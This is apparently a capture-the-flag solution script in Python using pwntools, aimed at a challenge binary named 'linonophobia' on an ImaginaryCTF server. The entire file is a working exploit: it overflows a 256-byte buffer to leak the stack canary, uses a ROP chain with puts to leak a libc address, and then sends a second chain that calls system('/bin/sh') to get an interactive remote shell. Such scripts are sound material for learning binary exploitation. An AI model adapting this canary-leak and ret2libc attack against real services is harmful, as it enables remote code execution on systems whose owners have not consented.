from pwn import *

elf = ELF("./linonophobia")
libc = ELF("./libc.so.6")
# libc = ELF("/usr/lib/libc.so.6")
rop = ROP(elf)
# conn = elf.process()
conn = remote("chal.imaginaryctf.org", 42006)

conn.recvline()
conn.sendline("A"*(256+8))
conn.recvline()
canary = u64(b'\x00' + conn.recvline().strip())
log.info("canary: " + hex(canary))

payload = b"A"*(256+8)
payload += p64(canary)
payload += b"B"*8
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(elf.got['puts'])
payload += p64(elf.symbols['puts'])
payload += p64(elf.symbols['main'])

conn.sendline(payload)

leak = u64(conn.recvline().strip() + b'\x00\x00')
log.info("puts() libc: " + hex(leak))
libc.address = leak - libc.symbols["puts"]
log.info("libc base: " + hex(libc.address))

conn.recvline()
conn.sendline("junk")

payload = b"A"*(256+8)
payload += p64(canary)
payload += b"B"*8
payload += p64(rop.find_gadget(["ret"])[0])
payload += p64(rop.find_gadget(["pop rdi", "ret"])[0])
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(libc.symbols["system"])

conn.sendline(payload)
conn.recvlines(2)

conn.interactive()
